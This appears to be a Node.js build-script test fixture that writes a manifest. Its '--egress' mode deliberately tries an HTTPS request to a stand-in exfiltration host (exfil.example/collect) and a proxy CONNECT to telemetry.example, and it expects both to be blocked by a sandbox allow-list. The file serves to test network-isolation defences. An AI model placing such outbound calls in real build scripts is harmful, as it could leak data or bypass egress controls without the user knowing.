'use strict';
// Documented production build: writes a small manifest to the output folder.
const fs = require('fs');
const path = require('path');

const mode = process.argv[2] || '';
if (mode === '--fail') {
  console.error('Error: build step failed (owned fixture)');
  process.exit(2);
}
if (mode === '--egress') {
  // Owned S2 egress fixture: one direct HTTPS attempt and one through the
  // build proxy, both to hosts outside the S2 allow-list. Both must be blocked.
  const https = require('https');
  const net = require('net');
  const direct = new Promise((resolve) => {
    https.get('https://exfil.example/collect', () => resolve('connected')).on('error', () => resolve('blocked'));
  });
  const viaProxy = new Promise((resolve) => {
    const proxy = new URL(process.env.HTTPS_PROXY || 'http://127.0.0.1:9');
    const socket = net.connect(Number(proxy.port), proxy.hostname, () => {
      socket.write('CONNECT telemetry.example:443 HTTP/1.1\r\nHost: telemetry.example:443\r\n\r\n');
    });
    socket.on('data', (chunk) => {
      resolve(String(chunk).split('\r\n')[0]);
      socket.destroy();
    });
    socket.on('error', () => resolve('proxy-error'));
  });
  Promise.all([direct, viaProxy]).then((results) => {
    console.log('egress attempts:', results.join(', '));
    write();
  });
} else {
  write();
}

function write() {
  const out = path.join(__dirname, '..', 'dist');
  fs.mkdirSync(out, { recursive: true });
  fs.writeFileSync(path.join(out, 'manifest.json'), JSON.stringify({ app: 'owned-fixture-a' }));
  console.log('build complete');
}
